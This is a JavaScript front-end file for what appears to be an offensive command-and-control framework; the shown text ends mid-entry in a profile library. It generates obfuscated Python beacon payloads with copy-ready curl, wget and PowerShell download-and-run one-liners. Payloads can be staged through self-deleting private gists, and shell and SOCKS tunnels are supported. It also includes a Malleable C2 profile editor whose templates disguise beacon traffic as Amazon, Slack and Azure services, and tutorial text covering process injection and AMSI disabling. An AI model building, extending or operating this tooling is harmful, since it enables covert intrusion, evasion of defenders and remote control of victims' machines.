      host: document.getElementById("bg-ntlm-host")?.value?.trim() || "",
      port: parseInt(document.getElementById("bg-ntlm-port")?.value || "8080", 10) || 8080,
      domain: document.getElementById("bg-ntlm-domain")?.value?.trim() || "",
      username: document.getElementById("bg-ntlm-user")?.value || "",
      password: document.getElementById("bg-ntlm-pass")?.value || "",
      workstation: document.getElementById("bg-ntlm-ws")?.value?.trim() || ""
    }
  };
}

function bgValidateProxy(proxy){
  if(proxy.mode==="manual" && !proxy.url){
    toast("warn","Beacon Gen","Enter the proxy URL or switch to auto-discover",3000);
    return false;
  }
  if(proxy.ntlm.enabled && (!proxy.ntlm.username || !proxy.ntlm.password)){
    toast("warn","Beacon Gen","NTLM needs a username and password",3000);
    return false;
  }
  return true;
}

function bgTunnelChanged(){
  const opts = document.getElementById("bg-tunnel-opts");
  if(opts) opts.style.display = document.getElementById("bg-tunnel")?.checked ? "block" : "none";
}

// The tunnel block as the generator route reads it, or null for a build
// with no tunnel. Never a psk, identity or public_key: those are minted
// per build and registered before the artifact goes out, and the route
// refuses a request that supplies one -- so the form has nowhere to type
// one. `keepalive_seconds` is left out when the field is empty, because
// the route then fills in the endpoint's own default and this page has no
// business repeating that number.
function bgCollectTunnel(){
  if(!document.getElementById("bg-tunnel")?.checked) return null;
  const tunnel = {
    enabled: true,
    server: document.getElementById("bg-tunnel-server")?.value?.trim() || "",
    port: parseInt(document.getElementById("bg-tunnel-port")?.value || "0", 10) || 0,
    allow_slow_crypto: !!document.getElementById("bg-tunnel-slow")?.checked
  };
  const keepalive = parseInt(document.getElementById("bg-tunnel-keepalive")?.value || "", 10);
  if(!isNaN(keepalive)) tunnel.keepalive_seconds = keepalive;
  return tunnel;
}

// The route's own refusals, asked here so the operator reads them beside
// the field instead of as a 400. Deliberately nothing else: anything this
// does not catch comes back as the route's own message, unchanged, and a
// check invented here would be a second authority disagreeing with the
// one in `_tunnel_config_for_build`.
function bgValidateTunnel(tunnel){
  if(!tunnel) return true;
  if(!tunnel.server){
    toast("warn","Beacon Gen","The tunnel server is required: it is the host the build dials out to, written as the target's network can reach it",4000);
    return false;
  }
  if(/\s/.test(tunnel.server) || tunnel.server.indexOf("/") !== -1){
    toast("warn","Beacon Gen","The tunnel server must be a bare hostname or IP address: it is dialled directly and written into a CONNECT line, so a URL, a path or a stray space is a build that cannot connect",6000);
    return false;
  }
  if(!(tunnel.port >= 1 && tunnel.port <= 65535)){
    toast("warn","Beacon Gen","The tunnel port must be a port between 1 and 65535: it is the single port that serves the command channel and every relay",4000);
    return false;
  }
  return true;
}

// The one place the `tunnel` key is written, called by both delivery
// paths. A form with the box clear posts no key at all -- not an empty
// object and not a disabled block -- because the route reads the key's
// presence. Both paths build their own request body, and a tunnel added
// to one of them only is a build that silently loses its tunnel the
// moment an operator picks the other.
function bgWithTunnel(body, tunnel){
  if(tunnel) body.tunnel = tunnel;
  return body;
}

async function runBeaconGen(){
  const protos = bgCollectProtos();
  if(Object.keys(protos).length===0){ toast("warn","Beacon Gen","Select at least one transport protocol",3000); return; }
  if(protos.https && !protos.https.callback_url){ toast("warn","Beacon Gen","Enter the HTTPS callback URL",3000); return; }
  if(protos.dns && !protos.dns.domain){ toast("warn","Beacon Gen","Enter the DNS domain",3000); return; }
  if(protos.smb && !protos.smb.server){ toast("warn","Beacon Gen","Enter the SMB server IP",3000); return; }
  if(protos.quic && !protos.quic.server){ toast("warn","Beacon Gen","Enter the QUIC server address",3000); return; }
  const proxy = bgCollectProxy();
  if(!bgValidateProxy(proxy)) return;
  const tunnel = bgCollectTunnel();
  if(!bgValidateTunnel(tunnel)) return;
  const delivery = document.querySelector('input[name="bg-delivery"]:checked')?.value || "inline";
  if(delivery==="gist") return runBeaconGist();
  const key = document.getElementById("bg-key")?.value?.trim() || "";
  const interval = document.getElementById("bg-interval")?.value || "300";
  const jitter = document.getElementById("bg-jitter")?.value || "20";
  const layers = document.getElementById("bg-layers")?.value || "3";
  const btn = document.querySelector(".ave-run");
  if(btn){ btn.disabled=true; btn.textContent="Generating..."; }
  try{
    const data = await api("/api/server/beacon-gen", {
      method:"POST",
      body:JSON.stringify(bgWithTunnel({c2_url:protos.https?.callback_url||"", enc_key:key, interval, jitter, layers, protocols:protos, proxy:proxy}, tunnel))
    });
    if(data.error){ toast("err","Beacon Gen",data.error,4000); return; }
    const container = document.getElementById("bg-result");
    if(!container) return;
    // Escaped once, here, because it comes back from the server and is
    // rendered. Empty for a build with no tunnel, which is also what
    // leaves the line out.
    const tunId = esc(data.tunnel_identity);
    container.innerHTML =
      '<div class="bgen-result">'
      +'<div class="bgen-tab-bar">'
      +'<button class="bgen-tab active" onclick="bgenTab(this,\'unix\')">Linux / macOS</button>'
      +'<button class="bgen-tab" onclick="bgenTab(this,\'win\')">Windows</button>'
      +'<button class="bgen-tab" onclick="bgenTab(this,\'deob\')">'+ico("search")+' Deobfuscate</button>'
      +'</div>'
      +'<div class="bgen-code" id="bg-code">'+esc(data.oneliner_unix)+'</div>'
      +'<div id="bg-deob" style="display:none"></div>'
      +'<div class="bgen-meta" id="bg-meta">'
      +'<span>'+ico("lock")+' '+data.layers+' obfuscation layers</span>'
      +'<span>'+ico("archive")+' '+Math.round(data.size/1024)+' KB payload</span>'
      +'<span>'+ico("doc")+' '+Math.round(data.raw_size/1024)+' KB source</span>'
      +'</div>'
      +(tunId ? '<div style="font-size:10px;color:var(--text2);padding:4px 0">Tunnel identity <code>'+tunId+'</code> &middot; the key of the SOCKS and shell port tables in the Tunnel panel, and what you delete from the key store to retire this build</div>' : '')
      +'<button class="bgen-copy" onclick="bgenCopy()">'+ico("clipboard")+' Copy to Clipboard</button>'
      +'</div>';
    container._unix = data.oneliner_unix;
    container._win = data.oneliner_win;
    container._deob = data.deob;
    toast("ok","Beacon Gen","Payload generated ("+data.layers+" layers)",3000);
  }catch(e){
    toast("err","Beacon Gen","Generation failed: "+e.message,4000);
  }finally{
    if(btn){ btn.disabled=false; btn.innerHTML=ico("rocket")+" Generate Payload"; }
  }
}

async function runBeaconGist(){
  const protos = bgCollectProtos();
  const url = protos.https?.callback_url || document.getElementById("bg-url")?.value?.trim() || "";
  const key = document.getElementById("bg-key")?.value?.trim() || "";
  const interval = document.getElementById("bg-interval")?.value || "300";
  const jitter = document.getElementById("bg-jitter")?.value || "20";
  const layers = document.getElementById("bg-layers")?.value || "3";
  const filename = document.getElementById("bg-gist-fn")?.value?.trim() || "update.py";
  const proxy = bgCollectProxy();
  if(!bgValidateProxy(proxy)) return;
  const tunnel = bgCollectTunnel();
  if(!bgValidateTunnel(tunnel)) return;
  const btn = document.querySelector(".ave-run");
  if(btn){ btn.disabled=true; btn.textContent="Creating Gist..."; }
  try{
    const data = await api("/api/server/beacon-gist", {
      method:"POST",
      body:JSON.stringify(bgWithTunnel({c2_url:url, enc_key:key, interval, jitter, layers, filename, protocols:protos, proxy:proxy}, tunnel))
    });
    if(data.error){ toast("err","Beacon Gist",data.error,5000); return; }
    const container = document.getElementById("bg-result");
    if(!container) return;
    // As in `runBeaconGen`: escaped once, and empty for a build with no
    // tunnel.
    const tunId = esc(data.tunnel_identity);
    container.innerHTML =
      '<div class="bgen-result">'
      +'<div class="bgen-tab-bar">'
      +'<button class="bgen-tab active" onclick="bgenTab(this,\'unix\')">curl (Linux/macOS)</button>'
      +'<button class="bgen-tab" onclick="bgenTab(this,\'wget\')">wget</button>'
      +'<button class="bgen-tab" onclick="bgenTab(this,\'win\')">PowerShell</button>'
      +'</div>'
      +'<div class="bgen-code" id="bg-code">'+esc(data.oneliner_unix)+'</div>'
      +'<div class="bgen-meta" id="bg-meta">'
      +'<span>'+ico("lock")+' '+data.layers+' layers</span>'
      +'<span>'+ico("archive")+' '+Math.round(data.size/1024)+' KB</span>'
      +'<span style="color:var(--green)">'+ico("scissors")+' auto-delete on connect</span>'
      +'</div>'
      +'<div style="display:flex;gap:6px;align-self:flex-end">'
      +'<button class="bgen-copy" onclick="bgenCopy()">'+ico("clipboard")+' Copy</button>'
      +'<button class="bgen-copy" style="color:var(--orange);border-color:rgba(255,170,0,0.3)" onclick="bgenDeleteGist(\''+data.gist_id+'\')">'+ico("trash")+' Delete Gist</button>'
      +'</div>'
      +'<div style="font-size:10px;color:var(--text2);padding:4px 0">Gist: <a href="'+esc(data.gist_url)+'" target="_blank" style="color:var(--blue)">'+esc(data.gist_id)+'</a> &middot; File: '+esc(data.filename)+'</div>'
      +(tunId ? '<div style="font-size:10px;color:var(--text2);padding:4px 0">Tunnel identity <code>'+tunId+'</code> &middot; the key of the SOCKS and shell port tables in the Tunnel panel, and what you delete from the key store to retire this build</div>' : '')
      +'</div>';
    container._unix = data.oneliner_unix;
    container._win = data.oneliner_win;
    container._wget = data.oneliner_wget;
    toast("ok","Beacon Gist","Private gist created. Will auto-delete when agent connects.",5000);
  }catch(e){
    toast("err","Beacon Gist","Failed: "+e.message,4000);
  }finally{
    if(btn){ btn.disabled=false; btn.innerHTML=ico("rocket")+" Generate Payload"; }
  }
}

async function bgenDeleteGist(gistId){
  if(!confirm("Delete gist "+gistId+"?")) return;
  try{
    const data = await api("/api/server/beacon-gist/"+gistId, {method:"DELETE"});
    if(data.error){ toast("err","Gist",data.error,4000); return; }
    toast("ok","Gist","Gist "+gistId+" deleted",3000);
    const container = document.getElementById("bg-result");
    if(container) container.innerHTML = '<div style="text-align:center;padding:16px;color:var(--text2);font-size:12px">Gist deleted.</div>';
  }catch(e){
    toast("err","Gist","Delete failed: "+e.message,4000);
  }
}

function bgenTab(el, platform){
  el.parentElement.querySelectorAll(".bgen-tab").forEach(t=>t.classList.remove("active"));
  el.classList.add("active");
  const container = document.getElementById("bg-result");
  const code = document.getElementById("bg-code");
  const deob = document.getElementById("bg-deob");
  const meta = document.getElementById("bg-meta");
  if(!container || !code) return;
  if(platform==="deob" && deob){
    code.style.display="none";
    meta.style.display="none";
    deob.style.display="block";
    if(!deob.innerHTML){
      const layers = container._deob || [];
      let html = '<div class="bgen-deob-chain">';
      layers.forEach((l,i) => {
        const isRaw = l.layer === 0;
        const isOpen = isRaw;
        const desc = isRaw
          ? 'Python beacon source with embedded C2 configuration'
          : 'zlib.compress (level 9) + base64.b64encode + randomized import alias';
        html += '<div class="bgen-deob-step'+(isRaw?' raw':'')+(isOpen?' open':'')+'" onclick="bgenAccordion(this)">'
          +'<div class="bgen-deob-hdr">'
          +'<span class="bgen-deob-badge">'+(isRaw?'Original':'Layer '+l.layer)+'</span>'
          +'<div class="bgen-deob-right">'
          +'<span class="bgen-deob-size">'+Math.round(l.size/1024)+' KB</span>'
          +'<span class="bgen-deob-chevron">'+ico("chevron")+'</span>'
          +'</div></div>'
          +'<div class="bgen-deob-body">'
          +'<div class="bgen-deob-desc">'+desc+'</div>'
          +'<div class="bgen-code" style="color:'+(isRaw?'var(--green)':'var(--text)')+'">'+esc(l.preview)+(l.size>2000?'\n\n[... truncated ...]':'')+'</div>'
          +'</div></div>';
      });
      html += '</div>';
      deob.innerHTML = html;
    }
  }else{
    code.style.display="block";
    if(meta) meta.style.display="flex";
    if(deob) deob.style.display="none";
    code.textContent = platform==="win" ? container._win : platform==="wget" ? (container._wget||container._unix) : container._unix;
  }
}

async function bgenCopy(){
  const code = document.getElementById("bg-code");
  if(!code) return;
  try{
    await navigator.clipboard.writeText(code.textContent);
    toast("ok","Beacon Gen","Copied to clipboard",2000);
  }catch(e){
    const range = document.createRange();
    range.selectNodeContents(code);
    const sel = window.getSelection();
    sel.removeAllRanges(); sel.addRange(range);
    document.execCommand("copy");
    toast("ok","Beacon Gen","Copied to clipboard",2000);
  }
}

function bgenAccordion(el){
  const wasOpen = el.classList.contains("open");
  el.parentElement.querySelectorAll(".bgen-deob-step").forEach(s => s.classList.remove("open"));
  if(!wasOpen) el.classList.add("open");
}

// ── C2 Malleable Profile Editor ──

let _c2ProfileSource = "";

const C2PE_DEFAULT = `# Malleable C2 Profile — TrashPandaPaws
# Customize beacon traffic to blend with legitimate services

set sleeptime "60000";
set jitter    "20";
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36";

https-certificate {
    set CN   "*.azurewebsites.net";
    set O    "Microsoft Corporation";
    set C    "US";
    set validity "365";
}

http-get {
    set uri "/api/v2/telemetry /api/v2/events /collect";

    client {
        header "Accept" "application/json, text/plain, */*";
        header "Accept-Language" "en-US,en;q=0.9";

        metadata {
            base64url;
            prepend "session=";
            header "Cookie";
        }
    }

    server {
        header "Content-Type" "application/json; charset=utf-8";
        header "Cache-Control" "no-cache, no-store";
        header "X-Request-Id" "trace-aef2b";

        output {
            mask;
            base64;
            print;
        }
    }
}

http-post {
    set uri "/api/v2/submit /api/v2/report";

    client {
        header "Content-Type" "application/json";
        header "X-Correlation-Id" "req-78fd3";

        id {
            base64url;
            parameter "sid";
        }

        output {
            mask;
            base64;
            print;
        }
    }

    server {
        header "Content-Type" "application/json";

        output {
            mask;
            base64;
            print;
        }
    }
}
`;

function c2peHighlight(code){
  const lines = code.split("\n");
  return lines.map(line => {
    if(line.trimStart().startsWith("#"))
      return '<span class="c2pe-hl-comment">'+esc(line)+'</span>';
    let out = "";
    let i = 0;
    while(i < line.length){
      if(line[i] === '"'){
        let j = i+1;
        while(j < line.length && line[j] !== '"'){ if(line[j]==='\\') j++; j++; }
        if(j < line.length) j++;
        out += '<span class="c2pe-hl-string">'+esc(line.slice(i,j))+'</span>';
        i = j;
      } else if(line[i] === '#'){
        out += '<span class="c2pe-hl-comment">'+esc(line.slice(i))+'</span>';
        break;
      } else {
        let j = i;
        while(j < line.length && line[j] !== '"' && line[j] !== '#') j++;
        let chunk = line.slice(i,j);
        chunk = chunk.replace(/\b(http-get|http-post|http-stager|https-certificate|http-config|stage|process-inject|post-ex)\b/g,
          '<span class="c2pe-hl-block">$1</span>');
        chunk = chunk.replace(/\b(client|server|metadata|id|output|transform-x86|transform-x64|execute)\b/g,
          '<span class="c2pe-hl-block">$1</span>');
        chunk = chunk.replace(/\b(set|header|parameter)\b/g,
          '<span class="c2pe-hl-keyword">$1</span>');
        chunk = chunk.replace(/\b(base64url|base64|mask|netbios|netbiosu)\b/g,
          '<span class="c2pe-hl-transform">$1</span>');
        chunk = chunk.replace(/\b(prepend|append|print|uri-append|strrep|string|stringw)\b/g,
          '<span class="c2pe-hl-directive">$1</span>');
        out += chunk;
        i = j;
      }
    }
    return out;
  }).join("\n");
}

function c2peUpdateLines(ta, linesEl){
  const n = ta.value.split("\n").length;
  let h = "";
  for(let i=1;i<=n;i++) h+=i+"\n";
  linesEl.textContent = h;
}

function c2peSyncScroll(ta, pre, linesEl){
  pre.scrollTop = ta.scrollTop;
  pre.scrollLeft = ta.scrollLeft;
  linesEl.scrollTop = ta.scrollTop;
}

function showC2ProfileEditor(){
  const overlay = document.createElement("div");
  overlay.className = "c2pe-overlay";
  overlay.onclick = e => { if(e.target===overlay){ _c2ProfileSource = overlay.querySelector("textarea")?.value || ""; overlay.remove(); }};

  const tutorial = `
<div class="c2pe-tut-section open">
  <div class="c2pe-tut-hdr" onclick="c2peTutToggle(this)">Overview <span class="chevron">${ico('chevron')}</span></div>
  <div class="c2pe-tut-body">
    <p>A <b>Malleable C2 Profile</b> defines how beacon traffic looks on the wire. It controls HTTP headers, URIs, encoding, and timing to make C2 traffic blend in with legitimate services.</p>
    <h4>Basic Syntax</h4>
    <pre># Comments start with #
set sleeptime "60000";   # Values in double quotes
set jitter    "20";      # Semicolons required

http-get {               # Block definitions
    client { ... }       # Nested blocks
    server { ... }
}</pre>
    <p><b>Rules:</b> All strings must use double quotes. Every statement ends with <code>;</code>. Blocks use <code>{ }</code>.</p>
  </div>
</div>
<div class="c2pe-tut-section">
  <div class="c2pe-tut-hdr" onclick="c2peTutToggle(this)">Global Options <span class="chevron">${ico('chevron')}</span></div>
  <div class="c2pe-tut-body">
    <table>
      <tr><th>Option</th><th>Description</th></tr>
      <tr><td><code>sleeptime</code></td><td>Callback interval in ms (e.g. "60000" = 60s)</td></tr>
      <tr><td><code>jitter</code></td><td>% randomization (0-99)</td></tr>
      <tr><td><code>useragent</code></td><td>HTTP User-Agent string</td></tr>
      <tr><td><code>dns_idle</code></td><td>IP for "no tasks" via DNS</td></tr>
      <tr><td><code>maxdns</code></td><td>Max DNS hostname length</td></tr>
      <tr><td><code>host_stage</code></td><td>Host payload for staging ("true"/"false")</td></tr>
      <tr><td><code>pipename</code></td><td>Named pipe for SMB beacons</td></tr>
      <tr><td><code>headers_remove</code></td><td>Comma-separated headers to strip</td></tr>
    </table>
  </div>
</div>
<div class="c2pe-tut-section">
  <div class="c2pe-tut-hdr" onclick="c2peTutToggle(this)">http-get / http-post <span class="chevron">${ico('chevron')}</span></div>
  <div class="c2pe-tut-body">
    <p>Define how beacon check-in (GET) and output submission (POST) look.</p>
    <pre>http-get {
    set uri "/api/v2/collect /updates";
    client {
        header "Accept" "application/json";
        metadata {
            base64url;
            prepend "session=";
            header "Cookie";
        }
    }
    server {
        output {
            mask;
            base64;
            print;
        }
    }
}</pre>
    <h4>Required Structure</h4>
    <p><code>http-get</code> client must contain a <code>metadata { }</code> block.<br>
    <code>http-post</code> client must contain <code>id { }</code> and <code>output { }</code> blocks.<br>
    Both need <code>client { }</code> and <code>server { }</code>.</p>
  </div>
</div>
<div class="c2pe-tut-section">
  <div class="c2pe-tut-hdr" onclick="c2peTutToggle(this)">Data Transforms <span class="chevron">${ico('chevron')}</span></div>
  <div class="c2pe-tut-body">
    <p>Transform blocks encode data for transport. Applied top-to-bottom.</p>
    <table>
      <tr><th>Transform</th><th>Effect</th></tr>
      <tr><td><code>base64</code></td><td>Base64 encode</td></tr>
      <tr><td><code>base64url</code></td><td>URL-safe base64</td></tr>
      <tr><td><code>mask</code></td><td>XOR with random key</td></tr>
      <tr><td><code>netbios</code></td><td>NetBIOS encode (lowercase)</td></tr>
      <tr><td><code>netbiosu</code></td><td>NetBIOS encode (uppercase)</td></tr>
      <tr><td><code>prepend</code></td><td>Prepend a string</td></tr>
      <tr><td><code>append</code></td><td>Append a string</td></tr>
    </table>
    <h4>Termination (required)</h4>
    <p>Every transform block must end with exactly one:</p>
    <table>
      <tr><td><code>print;</code></td><td>Data goes in HTTP body</td></tr>
      <tr><td><code>header "Name";</code></td><td>Data stored in a header</td></tr>
      <tr><td><code>parameter "Name";</code></td><td>Data in URL parameter</td></tr>
      <tr><td><code>uri-append;</code></td><td>Append to URI path</td></tr>
    </table>
  </div>
</div>
<div class="c2pe-tut-section">
  <div class="c2pe-tut-hdr" onclick="c2peTutToggle(this)">https-certificate <span class="chevron">${ico('chevron')}</span></div>
  <div class="c2pe-tut-body">
    <p>Configure the TLS certificate for HTTPS listeners.</p>
    <pre>https-certificate {
    set CN "*.example.com";
    set O  "Example Inc.";
    set C  "US";
    set validity "365";
}</pre>
    <p>Options: <code>C</code>, <code>CN</code>, <code>O</code>, <code>OU</code>, <code>L</code>, <code>ST</code>, <code>validity</code>, <code>keystore</code>, <code>password</code></p>
  </div>
</div>
<div class="c2pe-tut-section">
  <div class="c2pe-tut-hdr" onclick="c2peTutToggle(this)">stage / process-inject / post-ex <span class="chevron">${ico('chevron')}</span></div>
  <div class="c2pe-tut-body">
    <h4>stage { }</h4>
    <p>Controls Beacon DLL loading. Key options: <code>allocator</code>, <code>cleanup</code>, <code>obfuscate</code>, <code>sleep_mask</code>, <code>stomppe</code>, <code>userwx</code>, <code>smartinject</code>.</p>
    <pre>stage {
    set cleanup "true";
    set obfuscate "true";
    set sleep_mask "true";
    set userwx "false";
    transform-x86 {
        prepend "\\x90\\x90\\x90";
    }
}</pre>
    <h4>process-inject { }</h4>
    <p>Controls injection: <code>allocator</code> (VirtualAllocEx/NtMapViewOfSection), <code>min_alloc</code>, <code>startrwx</code>, <code>userwx</code>.</p>
    <h4>post-ex { }</h4>
    <p>Post-exploitation: <code>spawnto_x86</code>, <code>spawnto_x64</code>, <code>amsi_disable</code>, <code>keylogger</code>.</p>
  </div>
</div>
<div class="c2pe-tut-section">
  <div class="c2pe-tut-hdr" onclick="c2peTutToggle(this)">Example Profiles <span class="chevron">${ico('chevron')}</span></div>
  <div class="c2pe-tut-body">
    <p>Community profiles that mimic real services:</p>
    <table>
      <tr><th>Profile</th><th>Mimics</th></tr>
      <tr><td>amazon.profile</td><td>Amazon web traffic</td></tr>
      <tr><td>gmail.profile</td><td>Gmail API calls</td></tr>
      <tr><td>slack.profile</td><td>Slack API traffic</td></tr>
      <tr><td>office365_calendar</td><td>O365 calendar sync</td></tr>
      <tr><td>jquery-c2.4.2</td><td>jQuery CDN requests</td></tr>
      <tr><td>safebrowsing</td><td>Google Safe Browsing</td></tr>
    </table>
    <p style="margin-top:8px"><a href="https://github.com/BC-SECURITY/Malleable-C2-Profiles" target="_blank" style="color:var(--blue)">Browse community profiles on GitHub ${ico('external')}</a></p>
  </div>
</div>`;

  overlay.innerHTML = `
<div class="c2pe-panel">
  <button class="c2pe-close" title="Close the editor; the draft is kept" onclick="_c2ProfileSource=this.closest('.c2pe-panel').querySelector('textarea').value;this.closest('.c2pe-overlay').remove()">${ico('close')}</button>
  <div class="c2pe-topbar">
    <h2>${ico('shield')} Malleable C2 Profile Editor</h2>
    <button class="c2pe-lint-btn" onclick="c2peLint()">${ico('bolt')} Lint</button>
    <button onclick="c2peSaveProfile()" style="border-color:rgba(77,170,87,0.5);color:var(--green)">${ico('save')} Save &amp; Apply</button>
    <button onclick="c2pePushProfile()" style="border-color:rgba(255,26,26,0.4);color:var(--red)">${ico('antenna')} Push to Agents</button>
    <button onclick="showBurpImport()">${ico('search')} Import from Burp</button>
    <button onclick="showC2Library()">${ico('books')} Library</button>
    <button onclick="c2peLoadDefault()">${ico('doc')} Template</button>
    <button onclick="c2peClear()">${ico('trash')} Clear</button>
  </div>
  <div class="c2pe-body">
    <div class="c2pe-editor-wrap">
      <div class="c2pe-edit-container">
        <div class="c2pe-lines" id="c2pe-lines"></div>
        <pre id="c2pe-highlight"></pre>
        <textarea id="c2pe-textarea" spellcheck="false" placeholder="Paste or write your Malleable C2 profile here..."></textarea>
      </div>
      <div class="c2pe-lint-bar" id="c2pe-lint-bar"></div>
    </div>
    <div class="c2pe-sidebar">${tutorial}</div>
  </div>
</div>`;

  document.body.appendChild(overlay);

  const ta = document.getElementById("c2pe-textarea");
  const pre = document.getElementById("c2pe-highlight");
  const linesEl = document.getElementById("c2pe-lines");

  ta.value = _c2ProfileSource || "";
  function update(){
    pre.innerHTML = c2peHighlight(ta.value);
    c2peUpdateLines(ta, linesEl);
  }
  ta.addEventListener("input", update);
  ta.addEventListener("scroll", () => c2peSyncScroll(ta, pre, linesEl));
  ta.addEventListener("keydown", e => {
    if(e.key === "Tab"){
      e.preventDefault();
      const s = ta.selectionStart, en = ta.selectionEnd;
      ta.value = ta.value.substring(0,s)+"    "+ta.value.substring(en);
      ta.selectionStart = ta.selectionEnd = s+4;
      update();
    }
  });
  update();
  if(!_c2ProfileSource){
    api("/api/server/c2-profile/active").then(d => {
      if(d.source && d.source.trim()){
        _c2ProfileSource = d.source;
        ta.value = d.source;
        update();
      } else {
        c2peLoadDefault();
      }
    }).catch(() => c2peLoadDefault());
  }
}

function c2peLoadDefault(){
  const ta = document.getElementById("c2pe-textarea");
  if(!ta) return;
  ta.value = C2PE_DEFAULT;
  _c2ProfileSource = C2PE_DEFAULT;
  ta.dispatchEvent(new Event("input"));
}

function c2peClear(){
  const ta = document.getElementById("c2pe-textarea");
  if(!ta) return;
  ta.value = "";
  _c2ProfileSource = "";
  ta.dispatchEvent(new Event("input"));
  document.getElementById("c2pe-lint-bar").innerHTML = "";
}

async function c2peSaveProfile(){
  const ta = document.getElementById("c2pe-textarea");
  if(!ta || !ta.value.trim()){ toast("warn","C2 Profile","Editor is empty",3000); return; }
  _c2ProfileSource = ta.value;
  try{
    const data = await api("/api/server/c2-profile/save", {
      method:"POST",
      body:JSON.stringify({source: ta.value})
    });
    if(data.error){ toast("err","C2 Profile",data.error,4000); return; }
    const cfg = data.config || {};
    let msg = "Profile saved";
    if(cfg.useragent) msg += " — UA set";
    const nGet = (cfg.http_get?.uris||[]).length;
    const nPost = (cfg.http_post?.uris||[]).length;
    if(nGet||nPost) msg += ` — ${nGet} GET, ${nPost} POST URIs`;
    toast("ok","C2 Profile",msg,4000);
  }catch(e){
    toast("err","C2 Profile","Save failed: "+e.message,4000);
  }
}

async function c2pePushProfile(){
  try{
    const check = await api("/api/server/c2-profile/active");
    if(!check.active){
      toast("warn","C2 Profile","No saved profile — click Save & Apply first",4000);
      return;
    }
    const data = await api("/api/server/c2-profile/push", {
      method:"POST",
      body:JSON.stringify({all:true})
    });
    if(data.error){ toast("err","C2 Profile",data.error,4000); return; }
    toast("ok","C2 Profile","Profile pushed to "+data.count+" agent(s)",4000);
  }catch(e){
    toast("err","C2 Profile","Push failed: "+e.message,4000);
  }
}

async function c2peLint(){
  const ta = document.getElementById("c2pe-textarea");
  const bar = document.getElementById("c2pe-lint-bar");
  if(!ta || !bar) return;
  _c2ProfileSource = ta.value;
  try{
    const data = await api("/api/server/c2-profile/lint", {
      method:"POST",
      body: JSON.stringify({source: ta.value})
    });
    const all = [...(data.errors||[]),...(data.warnings||[]),...(data.info||[])];
    if(all.length === 0){
      bar.innerHTML = '<div class="c2pe-lint-summary" style="color:var(--green)">'+ico("check")+' Profile is valid — no issues found ('+data.line_count+' lines)</div>';
      toast("ok","C2 Profile","Profile is valid",3000);
      return;
    }
    const ec = (data.errors||[]).length, wc = (data.warnings||[]).length, ic = (data.info||[]).length;
    let html = '<div class="c2pe-lint-summary">';
    if(ec) html += '<span style="color:var(--red)">'+ec+' error'+(ec>1?'s':'')+'</span> ';
    if(wc) html += '<span style="color:var(--orange)">'+wc+' warning'+(wc>1?'s':'')+'</span> ';
    if(ic) html += '<span style="color:var(--blue)">'+ic+' info</span>';
    html += '</div>';
    all.forEach(item => {
      const sev = item.severity || "info";
      html += '<div class="c2pe-lint-item" onclick="c2peGotoLine('+item.line+')">'
        +'<span class="line">L'+item.line+'</span>'
        +'<span class="sev-'+sev+'">'+sev+'</span>'
        +'<span class="msg">'+esc(item.msg)+'</span>'
        +'</div>';
    });
    bar.innerHTML = html;
    if(ec) toast("err","C2 Profile",ec+" error(s) found",3000);
    else toast("ok","C2 Profile","Profile checked — "+wc+" warning(s)",3000);
  }catch(e){
    toast("err","C2 Profile","Lint failed: "+e.message,4000);
  }
}

function c2peGotoLine(n){
  const ta = document.getElementById("c2pe-textarea");
  if(!ta) return;
  const lines = ta.value.split("\n");
  let pos = 0;
  for(let i=0;i<Math.min(n-1,lines.length);i++) pos += lines[i].length+1;
  ta.focus();
  ta.setSelectionRange(pos, pos + (lines[n-1]||"").length);
  const lineHeight = 19.2;
  ta.scrollTop = Math.max(0, (n-5)*lineHeight);
}

function c2peTutToggle(el){
  const sec = el.closest(".c2pe-tut-section");
  if(!sec) return;
  const wasOpen = sec.classList.contains("open");
  sec.parentElement.querySelectorAll(".c2pe-tut-section").forEach(s => s.classList.remove("open"));
  if(!wasOpen) sec.classList.add("open");
}

const C2PE_LIBRARY = [
{name:"Amazon CDN",icon:"archive",desc:"Mimics Amazon CloudFront CDN traffic with typical e-commerce headers and cookie-based metadata.",tags:[["cdn","t-cdn"],["ecommerce","t-web"]],source:`# Amazon CloudFront CDN Profile
set sleeptime "45000";
set jitter    "35";
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36";
set host_stage "false";

https-certificate {
    set CN   "d1234abcdef.cloudfront.net";
    set O    "Amazon";
    set C    "US";
    set validity "365";
}

http-get {
    set uri "/images/shop /assets/product /content/media";

    client {
        header "Accept" "image/webp,image/apng,image/*,*/*;q=0.8";
        header "Accept-Encoding" "gzip, deflate, br";
        header "Referer" "https://www.amazon.com/";
        header "X-Amz-Cf-Id" "xQ3hR7vN9kpL2mW8jY1";

        metadata {
            base64url;
            prepend "session-id=";
            header "Cookie";
        }
    }

    server {
        header "Content-Type" "image/gif";
        header "Cache-Control" "max-age=31536000";
        header "X-Cache" "Hit from cloudfront";
        header "Via" "1.1 d1234abcdef.cloudfront.net (CloudFront)";

        output {
            mask;
            base64;
            print;
        }
    }
}

http-post {
    set uri "/api/cart/update /api/wishlist/sync";

    client {
        header "Content-Type" "application/json";
        header "X-Amz-RequestId" "SGBV4T5A2R1K3N8Q";

        id {
            base64url;
            parameter "ref";
        }

        output {
            mask;
            base64;
            print;
        }
    }

    server {
        header "Content-Type" "application/json";
        header "X-Amz-Cf-Pop" "FRA56-P4";

        output {
            mask;
            base64;
            print;
        }
    }
}
`},
{name:"Slack Webhook",icon:"chat",desc:"Emulates Slack API webhook and event subscription traffic patterns.",tags:[["saas","t-saas"],["api","t-api"]],source:`# Slack API Profile
set sleeptime "30000";
set jitter    "40";
set useragent "Slackbot 1.0 (+https://api.slack.com/robots)";
set host_stage "false";

https-certificate {
    set CN   "hooks.slack.com";
    set O    "Slack Technologies";
    set C    "US";
    set validity "365";
}

http-get {
    set uri "/api/conversations.history /api/channels.info /api/users.list";

    client {
        header "Accept" "application/json";
        header "Accept-Charset" "utf-8";

        metadata {
            base64url;
            prepend "xoxb-";
            header "Authorization";
        }
    }

    server {
        header "Content-Type" "application/json; charset=utf-8";
        header "X-Slack-Req-Id" "a1b2c3d4-e5f6-7890";
        header "Strict-Transport-Security" "max-age=31536000";

        output {
            mask;
            base64;
            prepend "{\\"ok\\":true,\\"messages\\":[{\\"text\\":\\"";
            append "\\"}]}";
            print;
        }
    }
}

http-post {
    set uri "/api/chat.postMessage /api/files.upload";

    client {
